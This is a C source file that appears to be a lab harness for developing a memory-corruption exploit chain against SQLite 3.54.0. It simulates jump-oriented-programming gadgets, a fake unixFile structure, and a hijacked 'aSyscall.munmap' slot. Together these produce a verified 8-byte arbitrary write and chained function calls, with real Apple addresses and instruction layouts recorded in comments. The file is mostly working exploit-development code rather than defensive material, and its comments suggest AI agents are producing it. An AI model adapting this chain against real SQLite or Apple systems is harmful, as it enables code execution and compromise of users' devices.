/*
 * sim_stage2.c - stage2lab driver (Linux x86_64, SQLite 3.54.0, XZone sim).
 *
 * COPY of agents/xlog-lab/sim_xlog.c + the lab simulation of the STEP-2 chain
 * of agents/jop-step2/RAPPORT.md §3 and agents/blueprint-root §3.3
 * ("xlog_unixclose"): after the xLog route (xLog -> gadget -> fn(arg)),
 *   xLog = S(gadget)   gadget: fn=[p+0x18], x0=[p+0x20], call fn(x0)
 *   fn   = S(T)        T = unixClose 0x19e7eb618 (Apple 27.3): field layout
 *                      of a fake unixFile at A0: reads [A0+0xa0], [A0+0x10],
 *                      [A0+0x30] (must be 0), [A0+0x18] (bit31 set = skip
 *                      close), [A0+0x68] (arg0), [A0+0x58] (arg1); calls
 *                      aSyscall.munmap slot(arg0, arg1); zeroises A0..A0+0xc0.
 *   munmap slot (lab global nb_asys_munmap_slot, stand-in for the writable
 *                      slot aSyscall.munmap 0x1ef3aacd0) := F
 *   F = write-8 thunk  0x19e803ff8: ldr x8,[x0,#8]; str x8,[x1]; ret
 *                      => *(u64*)arg1 = *(u64*)(arg0+8)
 * Result of the lab chain: F(arg0, arg1) called with BOTH 64-bit arguments
 * chosen, and an 8-byte arbitrary write verified on nb_write_target.
 *
 * There is no PAC in the lab (non-PIE x86_64): the "signed pointers" are plain
 * addresses, exactly like agents/xlog-lab.  Everything is simulated in C; the
 * Apple offsets are kept in the field layout of nb_unixclose / nb_write8_thunk.
 *
 * Lab globals (all zero / known at build, non-PIE, reachable by the low32
 * pivot since the heap shares high32 == 0 with the binary, xz_sim_brk.c):
 *   nb_asys_munmap_slot : the "aSyscall.munmap" slot that the payload swaps
 *   nb_fake_unixfile[]  : A0, the fake unixFile (0xc0 bytes, zeroed by T)
 *   nb_src[]            : source structure; [nb_src+8] = 8-byte value to write
 *   nb_write_target     : destination of the 8-byte write (sentinel at start)
 *
 * sim_chain2.c - chain2-lab driver (Linux x86_64, SQLite 3.54.0, XZone sim).
 *
 * COPY of agents/stage2lab/sim_stage2.c + the two-call chaining stand-ins:
 *   - nb_chain2_target2(x): second 1-arg lab target (distinct effect/log);
 *   - nb_fake_unixfile2 / nb_src2 / nb_t2 / nb_write_target2: second round
 *     structures for the chained T->F call and the gadget route.
 * Lab globals (all non-PIE, reachable by the low32 pivot since heap high32=0):
 *   nb_asys_munmap_slot (aSyscall.munmap stand-in), nb_fake_unixfile (A0),
 *   nb_fake_unixfile2 (A0b), nb_src / nb_src2, nb_t2 (struct p for gadget:
 *   [p+0x18]=fn2, [p+0x20]=arg2), nb_write_target, nb_write_target2.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>
#include <stdint.h>
#include <sys/mman.h>
#include <signal.h>
#include <ucontext.h>
#include <execinfo.h>
#include "sqlite3.h"
#include "xz_sim.h"

static volatile uint32_t *g_canary = 0;

extern void *nb_ftstabs[32];
extern int nb_nftstab;
extern int nb_jop_armed;
extern int nb_jop_want_arm;
extern long nb_jop_free_count;
extern int nb_jop_memtrace;

int nb_jop_memtrace = 0;
int nb_ff_trace = 0;
static int g_jop_trace = 1;
static int g_jop_call = 0;
static int g_jop_bt = 0;
static int g_jop_bt_max = 3;
static long g_jop_max = 40;
static unsigned long g_jop_target_x = 0;
static int g_jop_target_hits = 0;

void nb_jop_target(unsigned long x){
  g_jop_target_x = x;
  g_jop_target_hits++;
  fprintf(stderr, "NBJOP_TARGET x=0x%016lx hits=%d\n", x, g_jop_target_hits);
}

/* ---------------- xlog-lab part (unchanged) ---------------- */
int nb_xlog_trace = 0;
extern void *nb_xlog_cfg_xlog(void);
extern void *nb_xlog_cfg_plogarg(void);
extern void *nb_xlog_cfg_xtest(void);
extern void *nb_xlog_cfg_blocal(void);
static unsigned long g_xlog_gadget_hits = 0;
static int g_xlog_fn_big = 0;
static int g_xlog_fn_small = 0;
static unsigned long g_xlog_fn_arg = 0;

/* ---------------- stage2lab additions ---------------- */

/* Lab "aSyscall.munmap" slot: overwritten by the payload (SetCookie) with
 * &nb_write8_thunk.  Initial value = a stand-in that only logs, so a run
 * that does NOT swap the slot proves the swap is what triggers F. */
extern volatile int nb_munmap_orig_hits;
static unsigned long nb_lab_fake_munmap(unsigned long a, unsigned long b){
  nb_munmap_orig_hits++;
  fprintf(stderr, "NBX2_MUNMAP_ORIG called a=0x%016lx b=0x%016lx (slot NOT swapped)\n", a, b);
  return 0;
}
unsigned long nb_asys_munmap_slot = 0;   /* set in main() to &nb_lab_fake_munmap */

/* A0: fake unixFile (zero-initialised BSS; T zeroises it again at the end). */
unsigned char nb_fake_unixfile[0xc0] __attribute__((aligned(8), used));
/* Source structure: [nb_src+8] holds the 8-byte value written by F. */
unsigned char nb_src[16] __attribute__((aligned(8), used));
unsigned char nb_fake_unixfile2[0xc0] __attribute__((aligned(8), used));
unsigned char nb_src2[16] __attribute__((aligned(8), used));
unsigned char nb_t2[0x28] __attribute__((aligned(8), used));
volatile unsigned long nb_write_target2 = 0x0BADF00DCAFE1234UL;
volatile int nb_chain2_target2_hits = 0;
volatile unsigned long nb_chain2_target2_arg = 0;

int nb_chain2_target2(unsigned long x){
  nb_chain2_target2_hits++;
  nb_chain2_target2_arg = x;
  fprintf(stderr, "NBCH2_TARGET2 x=0x%016lx hits=%d\n", x, nb_chain2_target2_hits);
  return 0;
}
/* Destination of the 8-byte arbitrary write (sentinel before the run). */
volatile unsigned long nb_write_target = 0xCAFEBABE12345678UL;
volatile int nb_write8_hits = 0;
volatile int nb_unixclose_hits = 0;
volatile int nb_munmap_orig_hits = 0;
volatile unsigned long nb_call_arg0 = 0, nb_call_arg1 = 0;

/* Lab stand-in for F = 0x19e803ff8 (4 insns):
 *   ldr x8,[x0,#8] ; str x8,[x1] ; mov w0,#0 ; ret
 * => *(u64*)arg1 = *(u64*)(arg0+8)  (unconditional 8-byte write) */
unsigned long nb_write8_thunk(unsigned long arg0, unsigned long arg1){
  unsigned long v = *(unsigned long *)(arg0 + 8);
  unsigned long old = *(volatile unsigned long *)arg1;
  *(volatile unsigned long *)arg1 = v;
  nb_write8_hits++;
  fprintf(stderr, "NBX2_WRITE8 F=write8 dst=0x%016lx old=0x%016lx new=0x%016lx hits=%d\n",
          arg1, old, v, nb_write8_hits);
  return 0;
}

/* Lab stand-in for T = unixClose 0x19e7eb618 (Apple 27.3), same field layout:
 * 0x19e7eb648 ldr x20,[x0,#0xa0] ; cbz           (a)
 * 0x19e7eb684 ldr x8,[x19,#0x10] ; cbz           (b)
 * 0x19e7eb6dc ldr x0,[x19,#0x68] ; cbz -> skip   arg0
 * 0x19e7eb6e4 ldr x8,[munmap slot]               F (swapped slot)
 * 0x19e7eb6ec ldr x1,[x19,#0x58]                 arg1
 * 0x19e7eb6f0 blraaz x8                          F(arg0, arg1)
 * 0x19e7eb6f4 str xzr,[x19,#0x68] ; stp xzr,xzr,[x19,#0x50]
 * 0x19e7eb6fc ldr w0,[x19,#0x18] ; tbnz w0,#31   close(fd) unless bit31
 * 0x19e7eb784 ldr x20,[x19,#0x30] ; cbz          (f)
 * 0x19e7eb814..2c stp q0,q0,[x19,#0xa0..0x00]    zeroise A0..A0+0xbf
 * 0x19e7eb844 retour w0=0
 * The two mutex calls on the real unixBigLock are not simulated in the lab. */
unsigned long nb_unixclose(unsigned long a0, unsigned long x1, unsigned long x2){
  unsigned char *A = (unsigned char *)a0;
  unsigned long v;
  (void)x2;
  nb_unixclose_hits++;
  fprintf(stderr, "NBX2_UNIXCLOSE T pFile=0x%016lx x1=0x%lx\n", a0, x1);
  if( a0 == 0 ){ fprintf(stderr, "NBX2_UNIXCLOSE pFile NULL -> return\n"); return 0; }
  /* A0 must be the zero-filled fake unixFile; the payload only sets 3 fields. */
  if( a0 != (unsigned long)nb_fake_unixfile )
    fprintf(stderr, "NBX2_UNIXCLOSE WARNING pFile != A0 (nb_fake_unixfile)\n");
  if( *(unsigned long *)(A + 0xa0) )
    fprintf(stderr, "NBX2_UNIXCLOSE branch(a): [pFile+0xa0]=0x%016lx != 0 (lab: ignored)\n",
            *(unsigned long *)(A + 0xa0));
  if( *(unsigned long *)(A + 0x10) )
    fprintf(stderr, "NBX2_UNIXCLOSE branch(b): [pFile+0x10]=0x%016lx != 0 (lab: ignored)\n",
            *(unsigned long *)(A + 0x10));
  v = *(unsigned long *)(A + 0x68);
  if( v ){
    unsigned long fn = *(volatile unsigned long *)&nb_asys_munmap_slot;
    unsigned long a1 = *(unsigned long *)(A + 0x58);
    nb_call_arg0 = v; nb_call_arg1 = a1;
    fprintf(stderr, "NBX2_CALL slot(munmap)@%p=0x%016lx arg0=0x%016lx arg1=0x%016lx\n",
            (void *)&nb_asys_munmap_slot, fn, v, a1);
    ((unsigned long (*)(unsigned long, unsigned long))fn)(v, a1);
  }else{
    fprintf(stderr, "NBX2_UNIXCLOSE [pFile+0x68]==0 -> call skipped\n");
  }
  /* str xzr,[x19,#0x68] ; stp xzr,xzr,[x19,#0x50] */
  *(unsigned long *)(A + 0x68) = 0;
  *(unsigned long *)(A + 0x50) = 0; *(unsigned long *)(A + 0x58) = 0; *(unsigned long *)(A + 0x60) = 0;
  {
    unsigned int fd = *(unsigned int *)(A + 0x18);
    if( fd & 0x80000000u )
      fprintf(stderr, "NBX2_UNIXCLOSE close skipped ([pFile+0x18]=0x%08x)\n", fd);
    else
      fprintf(stderr, "NBX2_UNIXCLOSE close path fd=%u (lab: aSyscall.close not simulated)\n", fd);
  }
  if( *(unsigned long *)(A + 0x30) )
    fprintf(stderr, "NBX2_UNIXCLOSE branch(f): [pFile+0x30]=0x%016lx != 0 (lab: ignored)\n",
            *(unsigned long *)(A + 0x30));
  /* 6 x stp q0 = 0xc0 bytes */
  memset(A, 0, 0xc0);
  fprintf(stderr, "NBX2_UNIXCLOSE zeroised pFile..pFile+0xbf\n");
  return 0;
}

int nb_xlog_target(unsigned long x){
  if( x > 0xffffffffUL ){
    g_xlog_fn_big++;
    g_xlog_fn_arg = x;
    fprintf(stderr, "NBXLOG_TARGET big x=0x%016lx hits_big=%d\n", x, g_xlog_fn_big);
  }else{
    g_xlog_fn_small++;
    fprintf(stderr, "NBXLOG_TARGET small x=%lu (xTestCallback/FaultSim)\n", x);
  }
  return 0;
}

/* Lab stand-in for gadget 0x19e913078: fn=[p+0x18], arg=[p+0x20], call fn(arg).
 * The arm64e gadget passes x1=&small stack struct, x2=zMsg residuals; the lab
 * passes x1=0x51 (marker) and x2=zMsg — nb_unixclose ignores both. */
void nb_xlog_gadget(void *p, int rc, const char *zMsg){
  unsigned long fn = ((unsigned long *)p)[3];
  unsigned long x0 = ((unsigned long *)p)[4];
  g_xlog_gadget_hits++;
  fprintf(stderr, "NBXLOG_GADGET n=%lu p=%p rc=%d fn=%016lx arg=%016lx zMsg=%.80s\n",
          g_xlog_gadget_hits, p, rc, fn, x0, zMsg ? zMsg : "(null)");
  if( fn )
    ((unsigned long (*)(unsigned long, unsigned long, const char *))fn)(x0, 0x51, zMsg);
}

int nb_jop_free_hook(void *p){
  size_t sz = 0;
  size_t i;
  unsigned long q3 = 0, q4 = 0;
  sz = nb_size(p);
  if( g_jop_trace && nb_jop_free_count <= g_jop_max ){
    if( sz >= 0x28 ){
      unsigned long *q = (unsigned long *)p;
      q3 = q[3]; q4 = q[4];
    }
    fprintf(stderr, "NBJOP_FREE n=%ld p=%p sz=%zu fn(q3)=%016lx x0(q4)=%016lx bytes=",
            nb_jop_free_count, p, sz, q3, q4);
    for(i = 0; i < sz && i < 48; i++) fprintf(stderr, "%02x", ((unsigned char *)p)[i]);
    fprintf(stderr, "\n");
    if( g_jop_bt && nb_jop_free_count <= g_jop_bt_max ){
      void *bt[16]; int nbt = backtrace(bt, 16); int k;
      for(k = 1; k < nbt && k < 10; k++) fprintf(stderr, "  NBJOP_BT n=%ld [%d]=%p\n", nb_jop_free_count, k, bt[k]);
    }
  }
  {
    const char *dump = getenv("NB_JOP_DUMP1");
    if( dump && dump[0] && nb_jop_free_count == 1 ){
      FILE *f = fopen(dump, "wb");
      if( f ){ fwrite(p, 1, sz, f); fclose(f); }
    }
  }
  if( g_jop_call && sz >= 0x28 ){
    unsigned long *q = (unsigned long *)p;
    if( (void *)q[3] == (void *)nb_jop_target ){
      fprintf(stderr, "NBJOP_CALL n=%ld p=%p -> nb_jop_target(0x%016lx)\n", nb_jop_free_count, p, q[4]);
      nb_jop_target(q[4]);
      nb_jop_armed = 0;
      return 1;
    }
  }
  return 0;
}

static void nb_dump_ftstabs(const char *when){
  int i;
  for (i = 0; i < nb_nftstab && i < 32; i++) {
    unsigned char *p = (unsigned char *)nb_ftstabs[i];
    if (!p) continue;
    fprintf(stderr, "NBFTSTAB_DUMP(%s) i=%d ptr=%p iSavepoint=%08x pad=%08x pSortCsr=%p pConfig=%p pStorage=%p pGlobal=%p\n",
            when, i, (void *)p, (unsigned)*(int *)(p + 0x40), (unsigned)*(int *)(p + 0x44),
            *(void **)(p + 0x38), *(void **)(p + 0x18), *(void **)(p + 0x28), *(void **)(p + 0x30));
  }
}

static int nb_a0_zeroed(void){
  int i;
  for (i = 0; i < 0xc0; i++) if (nb_fake_unixfile[i]) return 0;
  return 1;
}

static void nb_summary_stage2(const char *when){
  fprintf(stderr, "NBX2_SUMMARY(%s) gadget=%lu unixclose=%lu write8=%lu munmap_orig=%lu"
          " call_arg0=0x%016lx call_arg1=0x%016lx target=0x%016lx a0_zero=%d\n",
          when, g_xlog_gadget_hits, (unsigned long)nb_unixclose_hits,
          (unsigned long)nb_write8_hits, (unsigned long)nb_munmap_orig_hits,
          nb_call_arg0, nb_call_arg1, (unsigned long)nb_write_target, nb_a0_zeroed());
}

static int nb_a0b_zeroed(void){
  int i;
  for (i = 0; i < 0xc0; i++) if (nb_fake_unixfile2[i]) return 0;
  return 1;
}

static void nb_summary_chain2(const char *when){
  fprintf(stderr, "NBCH2_SUMMARY(%s) gadget=%lu unixclose=%lu write8=%lu target2=%d"
          " target2_arg=0x%016lx target=0x%016lx target2_cell=0x%016lx a0_zero=%d a0b_zero=%d\n",
          when, g_xlog_gadget_hits, (unsigned long)nb_unixclose_hits,
          (unsigned long)nb_write8_hits, (int)nb_chain2_target2_hits,
          nb_chain2_target2_arg, (unsigned long)nb_write_target,
          (unsigned long)nb_write_target2, nb_a0_zeroed(), nb_a0b_zeroed());
}

static void nb_segv(int sig, siginfo_t *si, void *uc){
  void *bt[24];
  int n, i;
  fprintf(stderr, "NBSEGV sig=%d addr=%p rip=%p\n", sig, si ? si->si_addr : 0,
          (void *)((ucontext_t *)uc)->uc_mcontext.gregs[REG_RIP]);
  n = backtrace(bt, 24);
  for (i = 0; i < n; i++) fprintf(stderr, "  NBSEGV_BT[%d]=%p\n", i, bt[i]);
  if( g_canary ) fprintf(stderr, "XZ_PIVOT_AFTER_SEGV=%08x\n", *g_canary);
  fprintf(stderr, "NBJOP_SUMMARY armed=%d want=%d frees=%ld call=%d target_hits=%d target_x=0x%016lx\n",
          nb_jop_armed, nb_jop_want_arm, nb_jop_free_count, g_jop_call, g_jop_target_hits, g_jop_target_x);
  nb_dump_ftstabs("segv");
  fprintf(stderr, "NBXLOG_SUMMARY(segv) gadget_hits=%lu fn_big=%d fn_small=%d arg=0x%016lx\n",
          g_xlog_gadget_hits, g_xlog_fn_big, g_xlog_fn_small, g_xlog_fn_arg);
  nb_summary_stage2("segv");
  nb_summary_chain2("segv");
  _exit(139);
}
static void nb_install(void){
  struct sigaction sa; memset(&sa, 0, sizeof(sa));
  sa.sa_sigaction = nb_segv; sa.sa_flags = SA_SIGINFO;
  sigaction(SIGSEGV, &sa, 0); sigaction(SIGBUS, &sa, 0);
}

unsigned char xz_fake_leaf[4096] __attribute__((used));

int main(int argc, char **argv) {
  sqlite3 *db = 0;
  char sql[2048];
  char *err = 0;
  int rc;
  const char *low, *v;
  void *probe;
  uintptr_t base;
  nb_install();
  nb_asys_munmap_slot = (unsigned long)&nb_lab_fake_munmap;
  if (argc >= 2 && strcmp(argv[1], "probe") == 0) {
    printf("NBCH2_ADDR xlog=%p plogarg=%p xtest=%p blocal=%p gadget=%p unixclose=%p"
           " write8=%p munmapslot=%p a0=%p a0b=%p src=%p src2=%p t2=%p target=%p"
           " target2=%p fn2=%p\n",
           nb_xlog_cfg_xlog(), nb_xlog_cfg_plogarg(), nb_xlog_cfg_xtest(),
           nb_xlog_cfg_blocal(), (void *)nb_xlog_gadget, (void *)nb_unixclose,
           (void *)nb_write8_thunk, (void *)&nb_asys_munmap_slot,
           (void *)nb_fake_unixfile, (void *)nb_fake_unixfile2, (void *)nb_src,
           (void *)nb_src2, (void *)nb_t2, (void *)&nb_write_target,
           (void *)&nb_write_target2, (void *)nb_chain2_target2);
    return 0;
  }
  if (argc < 4 || strcmp(argv[1], "run") != 0) {
    fprintf(stderr, "usage: %s run <db> <out> | %s probe\n", argv[0], argv[0]);
    return 1;
  }
  v = getenv("NB_JOP_ARM");
  if( v && v[0]=='1' ){ nb_jop_want_arm = 1; }
  v = getenv("NB_JOP_CALL");
  if( v && v[0]=='1' ){ g_jop_call = 1; }
  v = getenv("NB_JOP_TRACE");
  if( v && v[0]=='0' ){ g_jop_trace = 0; }
  v = getenv("NB_JOP_BT");
  if( v && v[0]=='1' ){ g_jop_bt = 1; }
  v = getenv("NB_FF_TRACE");
  if( v && v[0]=='1' ){ nb_ff_trace = 1; }
  v = getenv("NB_XLOG_TRACE");
  if( v && v[0]=='1' ){ nb_xlog_trace = 1; }
  v = getenv("NB_JOP_MEMTRACE");
  if( v && v[0]=='1' ){ nb_jop_memtrace = 1; }
  v = getenv("NB_JOP_MAX");
  if( v && v[0] ){ g_jop_max = atol(v); }
  fprintf(stderr, "NBJOP_SETUP want_arm=%d call=%d trace=%d max=%ld target=%p\n",
          nb_jop_want_arm, g_jop_call, g_jop_trace, g_jop_max, (void *)nb_jop_target);
  low = getenv("XZ_PIVOT_LOW");
  if (low && low[0]) {
    probe = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (probe == MAP_FAILED) { perror("probe mmap"); return 1; }
    base = (((uintptr_t)probe & ~(uintptr_t)0xffffffffULL)
            | (uintptr_t)(strtoull(low, 0, 16) - 0x1000));
    munmap(probe, 0x1000);
    void *m = mmap((void *)base, 0x4000, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
    if (m == MAP_FAILED) { perror("canary mmap"); return 1; }
    g_canary = (volatile uint32_t *)(base + 0x1000);
    *g_canary = 0x11111111u;
    fprintf(stderr, "XZ_PIVOT_CANARY=%p low=%08x\n", (void *)g_canary,
            (unsigned)(uintptr_t)g_canary);
  }
  fprintf(stderr, "XZ_FAKE_LEAF_ADDR=%p\n", (void *)xz_fake_leaf);
  fprintf(stderr, "NBX2_SETUP munmapslot_init=0x%016lx target_init=0x%016lx\n",
          nb_asys_munmap_slot, (unsigned long)nb_write_target);
  rc = sqlite3_open_v2(argv[2], &db, SQLITE_OPEN_READONLY, 0);
  if (rc != SQLITE_OK) {
    fprintf(stderr, "open(%s) rc=%d: %s\n", argv[2], rc,
            db ? sqlite3_errmsg(db) : "(no db)");
    return 2;
  }
  remove(argv[3]);
  snprintf(sql, sizeof(sql), "VACUUM main INTO '%s'", argv[3]);
  rc = sqlite3_exec(db, sql, 0, 0, &err);
  printf("VACUUM main INTO '%s': rc=%d extended=%d err=%s\n",
         argv[3], rc, sqlite3_extended_errcode(db), err ? err : "(none)");
  sqlite3_free(err);
  sqlite3_close(db);
  if( g_canary ) fprintf(stderr, "XZ_PIVOT_VALUE=%08x qword=%08x%08x\n", *g_canary,
        ((volatile uint32_t *)g_canary)[1], ((volatile uint32_t *)g_canary)[0]);
  fprintf(stderr, "NBJOP_SUMMARY armed=%d want=%d frees=%ld call=%d target_hits=%d target_x=0x%016lx\n",
          nb_jop_armed, nb_jop_want_arm, nb_jop_free_count, g_jop_call, g_jop_target_hits, g_jop_target_x);
  nb_dump_ftstabs("end");
  fprintf(stderr, "NBXLOG_SUMMARY gadget_hits=%lu fn_big=%d fn_small=%d arg=0x%016lx\n",
          g_xlog_gadget_hits, g_xlog_fn_big, g_xlog_fn_small, g_xlog_fn_arg);
  nb_summary_stage2("end");
  nb_summary_chain2("end");
  return rc == SQLITE_OK ? 0 : 3;
}
